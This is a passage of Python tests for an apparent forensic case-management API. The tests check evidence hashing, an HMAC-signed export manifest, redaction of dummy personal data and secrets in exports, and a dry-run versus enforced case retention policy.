    test_db = str(tmp_path / "custody_sig.db")
    sample_bytes = b"From: ceo@corp.com\nTo: sec@corp.com\nSubject: Test\n\nhttp://198.51.100.42/drop\n"
    expected_sha = hashlib.sha256(sample_bytes).hexdigest()

    with patch.object(case_manager, "DB_PATH", test_db), \
         patch("src.api._enqueue_analysis", return_value="job-custody-1"), \
         patch.dict(os.environ, {"SENTINEL_CUSTODY_SIGNING_KEY": "custody-signing-secret"}):
        case_manager.init_db()
        client = TestClient(app)
        up = client.post(
            "/api/v1/analyze",
            files={"files": ("evidence.eml", sample_bytes, "message/rfc822")},
            data={"fast_mode": "true"},
        )
        assert up.status_code == 200
        body = up.json()
        cid = body["case_id"]
        assert body["ingest_hashes"][0]["filename"] == "evidence.eml"
        assert body["ingest_hashes"][0]["sha256"] == expected_sha

        case_manager.update_case(cid, {"artifacts": [], "report": "# Test", "timeline": "t1"})
        z_resp = client.get(f"/api/v1/cases/{cid}/export-zip")
        assert z_resp.status_code == 200
        with zipfile.ZipFile(io.BytesIO(z_resp.content), "r") as zf:
            names = set(zf.namelist())
            assert {"MANIFEST.sha256", "MANIFEST.sig"}.issubset(names)
            manifest_bytes = zf.read("MANIFEST.sha256")
            sig_doc = json.loads(zf.read("MANIFEST.sig").decode("utf-8"))
            assert sig_doc["algorithm"] == "HMAC-SHA256"
            expected_hmac = _hmac.new(b"custody-signing-secret", manifest_bytes, hashlib.sha256).hexdigest()
            assert sig_doc["hmac_sha256"] == expected_hmac
            triage_json = json.loads(zf.read("triage_notes.json").decode("utf-8"))
            assert triage_json["ingest_hashes"][0]["sha256"] == expected_sha
            assert expected_sha in zf.read("report.html").decode("utf-8")


def test_sanitized_redacted_custody_export_and_retention_policy(tmp_path):
    """Verify PII/secret/internal-IP redaction on custody export and dry-run/enforced case retention."""
    test_db = str(tmp_path / "retention.db")
    fake_aws = "AKIA" + "1234567890ABCDEF"
    fake_jwt = "eyJhbGciOiJIUzI1NiJ9." + "dummypayload"
    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        cid = case_manager.create_case("qwen3.5:9b")
        case_manager.update_case(cid, {
            "artifacts": [
                ForensicArtifact(
                    timestamp="2024-01-01T00:00:00Z",
                    source_type="EML_HEADER",
                    host="192.168.10.22",
                    user="alice@corp.example",
                    details=f"Authorization: Bearer {fake_jwt} from 10.20.30.40 password=SuperSecret123",
                    ioc_detected="198.51.100.77",
                )
            ],
            "timeline": "Internal host 192.168.10.22 (alice@corp.example) authenticated.",
            "report": f"Executive note mentioning {fake_aws} and Bearer tok_abc123.",
        })

        # Age the case timestamp back to 2024 so 30-day retention targets it cleanly
        conn = case_manager.get_db_connection()
        conn.execute("UPDATE cases SET timestamp = '2024-01-01T00:00:00Z' WHERE id = ?", (cid,))
        conn.commit()
        conn.close()

        client = TestClient(app)
        red_zip = client.get(f"/api/v1/cases/{cid}/export-zip?redacted=true")
        assert red_zip.status_code == 200
        with zipfile.ZipFile(io.BytesIO(red_zip.content), "r") as zf:
            rep_html = zf.read("report.html").decode("utf-8")
            rep_md = zf.read("report.md").decode("utf-8")
            triage_json = json.loads(zf.read("triage_notes.json").decode("utf-8"))
            assert triage_json["redacted"] is True
            assert "alice@corp.example" not in rep_html and "[REDACTED_EMAIL]" in rep_html
            assert "192.168.10.22" not in rep_html and "[REDACTED_INTERNAL_IP]" in rep_html
            assert "SuperSecret123" not in rep_html and "[REDACTED_SECRET]" in rep_html
            assert fake_aws not in rep_md and "AKIA[REDACTED]" in rep_md
            assert fake_jwt not in rep_html
            # External attacker IOC remains intact for legal/IOC sharing
            assert "198.51.100.77" in rep_html

        # Retention dry-run reports candidate without deleting; enforce deletes cleanly
        dry = client.post("/api/v1/cases/retention?days=30&dry_run=true")
        assert dry.status_code == 200 and dry.json()["deleted_count"] == 0
        assert cid in dry.json()["candidate_ids"]

        pruned = client.post("/api/v1/cases/retention?days=30&dry_run=false")
        assert pruned.status_code == 200 and pruned.json()["deleted_count"] == 1
        assert case_manager.get_case(cid) is None
